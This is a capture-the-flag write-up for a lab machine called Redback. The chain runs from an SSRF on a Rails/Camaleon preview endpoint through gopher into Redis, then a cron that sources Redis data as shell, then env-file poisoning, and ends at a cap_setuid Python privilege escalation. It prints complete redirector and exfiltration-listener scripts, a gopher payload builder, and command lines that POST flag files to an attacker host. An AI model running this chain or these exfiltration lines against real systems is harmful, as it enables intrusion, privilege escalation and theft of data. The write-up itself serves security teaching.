![cover](images/redback/cover.jpg)

## Overview

Redback is a hard Linux machine, 80 points, both flags: nginx plus Rails 7.1.6 in development mode running a Camaleon CMS, with a Redis cache behind it. The chain is an SSRF that becomes a blind gopher channel into Redis, a config polling cron that sources remote state as shell, a group writable env file sourced by a higher privileged cron, and a Python binary with cap_setuid as the final hop.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.102.138
PORT   STATE SERVICE
80/tcp open  http
$ curl -s http://10.10.102.138/ | grep -o "<title>[^<]*"
<title>Redback Security Group</title>
$ curl -s http://10.10.102.138/rails/info/properties | grep -iE "rails|ruby|root|environment|adapter"
Rails 7.1.6, ruby 3.4.12, app root /opt/redback/cms, development, sqlite3
```

The Rails environment page gives the whole stack away in one request, and the preview endpoint is an SSRF that echoes text bodies:

```bash
$ curl -s "http://10.10.102.138/ajax?action_name=preview&url=http://10.10.0.186:8891/"
<div class='preview-card'><pre>RB-OK</pre></div>
```

![the SSRF echo in a real browser](images/redback/ssrf_preview.png)

The /ajax preview endpoint is a planted Camaleon plugin. The scheme allowlist is checked on the initial URL only, and followlocation never re-validates, so my redirector 302s the fetch into gopher://127.0.0.1:6379.

## Enumeration: the internal health endpoint

The loopback-only health endpoint leaks the Redis password through the same SSRF:

```bash
$ curl -s "http://10.10.102.138/ajax?action_name=preview&url=http://127.0.0.1:3000/internal/health"
{"status":"ok","services":{"database":{"status":"connected","adapter":"sqlite3"},
"redis":{"status":"connected","url":"redis://:R3dis_Int3rnal_c4che@127.0.0.1:6379/0"}}}
```

![the internal health endpoint leaking the redis password](images/redback/health_json.png)

## The gopher channel

The redirector that turns the SSRF into a gopher channel, and the listener that receives exfiltration:

```bash
#!/usr/bin/env python3
# redir.py - 302 any encoded target
import http.server, base64
from urllib.parse import urlparse, parse_qs
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        if "u" in q:
            target = base64.urlsafe_b64decode(q["u"][0] + "===").decode()
            self.send_response(302)
            self.send_header("Location", target)
            self.end_headers()
        else:
            self.send_response(200); self.send_header("Content-Type", "text/plain")
            self.end_headers(); self.wfile.write(b"RB-OK\n")
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", 8891), H).serve_forever()
```

```bash
#!/usr/bin/env python3
# exfil.py - HTTP flag receiver
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        b = self.rfile.read(n)
        print(f"\n=== {self.path} ===\n{b.decode(errors='replace')}", flush=True)
        open("flags.log", "ab").write(b + b"\n")
        self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers()
        self.wfile.write(b"ok")
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", 8898), H).serve_forever()
```

The fire helper wraps a list of inline RESP commands into the gopher payload:

```bash
def fire(cmds):
    payload = ("\r\n".join(cmds) + "\r\nQUIT\r\n").encode()
    g = "gopher://127.0.0.1:6379/_" + urllib.parse.quote_from_bytes(b"\r\n" + payload, safe="")
    u = base64.urlsafe_b64encode(g.encode()).decode().rstrip("=")
    url = "http://10.10.102.138/ajax?action_name=preview&url=" + \
          urllib.parse.quote("http://10.10.0.186:8891/?u=" + u, safe="")
    subprocess.run(["curl", "-s", "-m", "15", url])
```

The AUTH is verified blind by timing. CLIENT PAUSE 2500 is honored only when the password is right:

```bash
$ python3 gopher.py
AUTH+PAUSE: 3.4s (>=3s = valid)
wrong+PAUSE: 0.8s
```

## The config poller

The slowlog tap shows what talks to Redis: every 60 seconds a cron job reads the app:config key. That cron then sources the value as a shell script, from /opt/redback/scripts/cache_refresh.sh read off the box:

```bash
* * * * * www-data /opt/redback/scripts/cache_refresh.sh
config=$(redis-cli -a "$REDIS_PASS" GET app:config)
printf '%s\n' "$config" > /tmp/.app_config
. /tmp/.app_config        # our value is executed!
```

## RCE as www-data

```bash
$ SET app:config "id > /opt/redback/cms/public/pwn.txt"
$ curl -s http://10.10.102.138/pwn.txt
uid=33(www-data) gid=33(www-data) groups=33(www-data),1001(devops)
```

![the gopher channel, the poller, and the www-data RCE](images/redback/t2_rce.png)

## User flag, env poisoning

www-data sits in devops, and /opt/redback/config/app.env is group writable by devops. A deploy cron runs every three minutes and sources that file, from /opt/redback/scripts/health_monitor.sh:

```bash
*/3 * * * * deploy /opt/redback/scripts/health_monitor.sh
. /opt/redback/config/app.env
curl -sf http://127.0.0.1:3000/ > /dev/null 2>&1
curl -sf http://127.0.0.1:6379/ > /dev/null 2>&1
```

A command substitution in an env line executes as deploy. Base64 avoids the inline quoting problems:

```bash
env = ("APP_NAME=redback\nMONITOR_INTERVAL=180\n"
       "LOG_LEVEL=info$(cat /home/deploy/user.txt | "
       "curl -s -X POST --data-binary @- http://10.10.0.186:8898/uf)\n")
b64 = base64.b64encode(env.encode()).decode()
fire(["AUTH R3dis_Int3rnal_c4che", 'SET app:config "echo ' + b64 + ' | base64 -d > /opt/redback/config/app.env"'])
$ # exfil listener:
nestcon{redback_user_7e8f27d33e50}
```

## Root, the cap_setuid python

/usr/local/bin/python3-priv is deploy-only Python with cap_setuid=ep. The same env line, one more tick, calls os.setuid(0) and exfils the root flag:

```bash
$ getcap /usr/local/bin/python3-priv
/usr/local/bin/python3-priv cap_setuid=ep
py = ('import os,urllib.request;os.setuid(0);'
      'urllib.request.urlopen("http://10.10.0.186:8898/rf",'
      'data=open("/root/root.txt","rb").read())')
env = ("APP_NAME=redback\nMONITOR_INTERVAL=180\n"
       "LOG_LEVEL=info$(/usr/local/bin/python3-priv -c '" + py + "')\n")
fire(["AUTH R3dis_Int3rnal_c4che", 'SET app:config "echo ' + base64.b64encode(env.encode()).decode() + ' | base64 -d > /opt/redback/config/app.env"'])
$ # exfil listener:
nestcon{redback_root_5816a0a7f3ba}
```

![the cap_setuid python exfiltrating the root flag](images/redback/t3_root.png)

## Flags and the generic patterns

```bash
user  nestcon{redback_user_7e8f27d33e50}
root  nestcon{redback_root_5816a0a7f3ba}
```

Generic patterns this box teaches: an SSRF plus gopher plus Redis is a blind command channel once you have the slowlog readback; a config polling cron that sources remote state is an execution sink; a group writable env file sourced by a higher privileged cron turns into a command substitution privesc; and getcap on non-standard binaries is always worth the check. Inline Redis values must contain no raw double quotes, base64 anything quoted.
